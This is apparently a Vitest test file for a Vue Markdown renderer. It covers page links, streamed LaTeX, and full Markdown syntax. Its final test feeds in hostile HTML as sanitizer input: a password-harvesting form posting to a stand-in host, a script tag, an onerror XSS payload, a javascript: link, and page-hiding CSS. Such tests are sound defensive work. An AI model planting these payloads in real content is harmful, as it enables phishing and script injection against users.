import { afterEach, beforeEach, expect, it } from 'vitest'
import { mount } from '@vue/test-utils'
import { computed } from 'vue'
import MarkdownContent from '@/components/Workspace/MarkdownContent.vue'
import { normalizeMathDelimiters } from '@/lib/learning/math-delimiters.js'
import { PAGE_COUNT, PAGE_LABEL } from '@/lib/learning/page-label.js'
import { locale } from '@/i18n/Index.js'

beforeEach(() => { locale.value = 'zh-CN' })

let wrapper = null
function render(props, provide = {}) {
  wrapper = mount(MarkdownContent, { props, global: { provide } })
  return wrapper
}
const text = element => element.textContent.replace(/\s+/g, ' ')
afterEach(() => { wrapper?.unmount(); wrapper = null })

it('renders [[p:n]] for an existing page as a link that reveals that page, and leaves others as text', async () => {
  const content = '见 [[p:2]] 与 [[p:9]]，代码 `[[p:1]]` 不变。'
  const view = render({ content }, { [PAGE_COUNT]: computed(() => 3), [PAGE_LABEL]: page => `第 ${page} 页` })
  const links = view.findAll('a.page-link')
  expect(links.map(link => link.text())).toEqual(['第 2 页'])
  expect(links[0].attributes('target')).toBeUndefined()
  expect(text(view.element)).toContain('[[p:9]]')
  expect(view.element.querySelector('code').textContent).toBe('[[p:1]]')
  await links[0].trigger('click')
  expect(view.emitted('reveal-page')).toEqual([[2]])
})

it('names a page link after the Markdown section and keeps [[p:n]] as text outside a learning area', () => {
  const sections = render({ content: '回顾 [[p:1]]' }, { [PAGE_COUNT]: computed(() => 2), [PAGE_LABEL]: () => '引言' })
  expect(sections.find('a.page-link').text()).toBe('引言')
  sections.unmount()
  const plain = render({ content: '回顾 [[p:1]]' })
  expect(plain.find('a.page-link').exists()).toBe(false)
  expect(text(plain.element)).toContain('[[p:1]]')
})

it('streams ordinary text while withholding unfinished equations', async () => {
  const view = render({ content: '推导：$x^', streaming: true })
  expect(text(view.element)).toContain('推导：')
  expect(text(view.element)).not.toContain('x^')
  view.setProps({ content: '公式：$x^2 + y^2$', streaming: false })
  await view.vm.$nextTick()
  expect(view.element.querySelector('.katex')).toBeTruthy()
})

it('renders model LaTeX inline and display delimiters, including restored content', async () => {
  const content = String.raw`能量信号 \(v(t)\) 的总能量：
\[
E_v=\int_{-\infty}^{\infty}v^2(t)\,dt
\]
正弦平均功率为 \(A^2/2\)。`
  const view = render({ content, streaming: false })
  await view.vm.$nextTick()
  expect(view.element.querySelectorAll('.katex')).toHaveLength(3)
  expect(view.element.querySelectorAll('.katex-display')).toHaveLength(1)
  expect(view.element.querySelector('.katex-error')).toBeNull()
})

it('does not interpret code, links, ordinary parentheses or escaped delimiters as math', async () => {
  const literal = '普通 (v(t)) 和 [A^2T]、[链接](https://example.com)。\n代码：`\\(x\\)`。\n```latex\n\\[x^2\\]\n```\n~~~\n\\(y\\)\n~~~\n\\\\(z\\\\)\n\n    \\[a\\]'
  const view = render({ content: literal, streaming: false })
  await view.vm.$nextTick()
  expect(view.element.querySelector('.katex')).toBeNull()
  expect(view.element.querySelectorAll('code')).toHaveLength(4)
  expect(view.element.querySelector('a').getAttribute('href')).toBe('https://example.com')
  expect(normalizeMathDelimiters(literal)).toBe(literal)
})

it('omits incomplete math from terminal answers while preserving stored source', async () => {
  for (const content of [String.raw`推导：\[x^`, '```latex\n\\[x\\]', String.raw`公式 \(x^2`, '公式 $x^2', '公式 $$x^2']) {
    expect(normalizeMathDelimiters(content)).toBe(content)
    const view = render({ content, streaming: false })
    await view.vm.$nextTick()
    if (content.startsWith('```')) expect(text(view.element)).toContain('x')
    else {
      expect(text(view.element)).not.toContain('x^')
      expect(text(view.element)).not.toContain('\\[')
    }
    expect(view.element.querySelector('.katex')).toBeNull()
    view.unmount()
    wrapper = null
  }
})

it('renders completed native dollar and slash math during streaming', async () => {
  const content = String.raw`自相关：\(R_x(\tau)\)，能量：$E$。`
  const view = render({ content, streaming: true })
  await view.vm.$nextTick()
  expect(view.element.querySelectorAll('.katex')).toHaveLength(2)
  view.setProps({ content, streaming: false })
  await view.vm.$nextTick()
  expect(view.element.querySelectorAll('.katex')).toHaveLength(2)
})

it.each([
  String.raw`$\frac{x}{2}$`, '$$\n\\frac{x}{2}\n$$',
  String.raw`\(\frac{x}{2}\)`, String.raw`\[\frac{x}{2}\]`,
  '```math\n\\frac{x}{2}\n```',
])('buffers every split of a formula and renders it atomically: %s', async (formula) => {
  const prefix = '前面的说明。\n\n'
  const view = render({ content: prefix, streaming: true })
  await view.vm.$nextTick()
  for (let index = 1; index <= formula.length; index++) {
    view.setProps({ content: prefix + formula.slice(0, index), streaming: true })
    await view.vm.$nextTick()
    expect(text(view.element)).toContain('前面的说明。')
    expect(view.element.querySelectorAll('.katex')).toHaveLength(index === formula.length ? 1 : 0)
    const visible = view.element.cloneNode(true)
    visible.querySelectorAll('.katex').forEach(node => node.remove())
    expect(text(visible)).not.toContain('\\frac')
    expect(text(visible)).not.toContain('公式未能显示')
    expect(text(visible)).not.toContain('x}{2')
    expect(text(visible)).not.toContain('```')
  }
  view.setProps({ content: prefix + formula + '\n\n后续文字。', streaming: true })
  await view.vm.$nextTick()
  expect(text(view.element)).toContain('后续文字。')
  expect(view.element.querySelectorAll('.katex')).toHaveLength(1)
})

it('keeps earlier equations stable while later formulas and split escapes are buffered', async () => {
  const prefix = String.raw`完整公式 $E$。然后 `
  const view = render({ content: prefix + '\\', streaming: true })
  await view.vm.$nextTick()
  expect(view.element.querySelectorAll('.katex')).toHaveLength(1)
  expect(text(view.element)).not.toContain('然后 \\')
  view.setProps({ content: prefix + String.raw`\(x^`, streaming: true })
  await view.vm.$nextTick()
  expect(view.element.querySelectorAll('.katex')).toHaveLength(1)
  expect(text(view.element)).not.toContain('x^')
  view.setProps({ content: prefix + String.raw`\(x^2\)。价格 \$5，代码 ` + '`\\(literal\\)`', streaming: true })
  await view.vm.$nextTick()
  expect(view.element.querySelectorAll('.katex')).toHaveLength(2)
  expect(text(view.element)).toContain('价格 $5')
  expect(view.element.querySelector('code').textContent).toBe('\\(literal\\)')
})

it('hides incomplete math fences after stop or restore without changing their source', async () => {
  const source = '说明。\n\n```math\n\\frac{x}{'
  expect(normalizeMathDelimiters(source)).toBe(source)
  const view = render({ content: source, streaming: false })
  await view.vm.$nextTick()
  expect(text(view.element)).toContain('说明。')
  expect(text(view.element)).not.toContain('\\frac')
})

it('renders the complete part of a stopped answer without exposing malformed or unclosed LaTeX', async () => {
  const content = String.raw`已收到的说明。完整公式 \(x^2\)。后续推导 \[\frac{`
  const view = render({ content, streaming: false })
  await view.vm.$nextTick()
  expect(text(view.element)).toContain('已收到的说明')
  expect(view.element.querySelector('.katex')).toBeTruthy()
  expect(text(view.element)).not.toContain('\\frac{')
  for (const formula of [String.raw`$\unknowncommand{x}$`, String.raw`$\frac{$`, String.raw`\[\frac{\]`]) {
    view.setProps({ content: `公式 ${formula}`, streaming: false })
    await view.vm.$nextTick()
    expect(text(view.element)).toContain('公式未能显示')
    expect(text(view.element)).not.toContain('unknowncommand')
    expect(text(view.element)).not.toContain('\\frac{')
    expect(view.element.querySelector('.katex-error')).toBeNull()
  }
})

it('renders the full Markdown syntax set', async () => {
  const content = [
    '# 标题', '', '| 列 A | 列 B |', '| --- | --- |', '| 1 | 2 |', '',
    '- [x] 已完成', '- [ ] 未完成', '',
    '~~删除~~ ==标记== ++插入++ H~2~O x^2^ :smile:', '',
    '术语', ': 定义内容', '',
    '*[HTML]: HyperText Markup Language', 'HTML 文档', '',
    '脚注[^1]', '', '[^1]: 脚注内容', '',
    '::: warning', '注意事项', ':::', '',
    '```js', 'const answer = 42', '```', '',
    '```math', 'x^2', '```', '',
    '**注意：**中文标点旁的粗体，化学式 $\\ce{2H2 + O2 -> 2H2O}$',
  ].join('\n')
  const view = render({ content, streaming: false })
  await view.vm.$nextTick()
  const root = view.element
  expect(root.querySelector('h1')?.textContent).toBe('标题')
  expect(root.querySelectorAll('table td')).toHaveLength(2)
  const boxes = root.querySelectorAll('.task-list-item input[type="checkbox"]')
  expect(boxes).toHaveLength(2)
  expect(boxes[0].checked).toBe(true)
  expect(boxes[0].disabled).toBe(true)
  expect(root.querySelector('s')?.textContent).toBe('删除')
  expect(root.querySelector('mark')?.textContent).toBe('标记')
  expect(root.querySelector('ins')?.textContent).toBe('插入')
  expect(root.querySelector('sub')?.textContent).toBe('2')
  expect(root.querySelector('sup')?.textContent).toBe('2')
  expect(text(root)).toContain('😄')
  expect(root.querySelector('dl dt')?.textContent).toBe('术语')
  expect(root.querySelector('abbr[title="HyperText Markup Language"]')).toBeTruthy()
  expect(root.querySelector('.footnotes')?.textContent).toContain('脚注内容')
  expect(root.querySelector('.warning')?.textContent).toContain('注意事项')
  const code = root.querySelector('.code-block pre code.language-js')
  expect(code?.textContent).toBe('const answer = 42\n')
  expect(code?.querySelector('.hljs-keyword')).toBeTruthy()
  expect(root.querySelector('.code-copy-btn')?.getAttribute('aria-label')).toBe('复制代码')
  expect(root.querySelector('.katex-display')).toBeTruthy()
  expect([...root.querySelectorAll('strong')].map(node => node.textContent)).toContain('注意：')
  expect(text(root)).not.toContain('**')
  // mhchem turns the reaction into math (the arrow is an SVG in the HTML, a → in the MathML); without it the
  // formula fails and is replaced by 「公式未能显示」.
  expect([...root.querySelectorAll('.katex-mathml')].some(node => node.textContent.includes('→'))).toBe(true)
  expect(text(root)).not.toContain('公式未能显示')
})

it('keeps model HTML from phishing, restyling the page or impersonating board hooks', async () => {
  const content = [
    '<form action="https://evil.test"><input name="password" type="password"><button>登录</button></form>',
    '<style>body { display: none }</style>',
    '<img src="x" onerror="alert(1)">',
    '<span data-quote-root data-quote-kind="page">伪造</span>',
    '<script>alert(1)</script>',
    '[外链](https://example.com) [站内](#footnote) <a href="javascript:alert(1)">坏链接</a>',
  ].join('\n\n')
  const view = render({ content, streaming: false })
  await view.vm.$nextTick()
  const root = view.element
  expect(root.querySelector('form, input, style, script')).toBeNull()
  expect(root.querySelector('[onerror]')).toBeNull()
  expect(root.querySelector('[data-quote-root]')).toBeNull()
  const external = root.querySelector('a[href="https://example.com"]')
  expect(external.getAttribute('target')).toBe('_blank')
  expect(external.getAttribute('rel')).toContain('noopener')
  expect(root.querySelector('a[href="#footnote"]').hasAttribute('target')).toBe(false)
  expect(root.querySelector('a[href^="javascript:"]')).toBeNull()
})
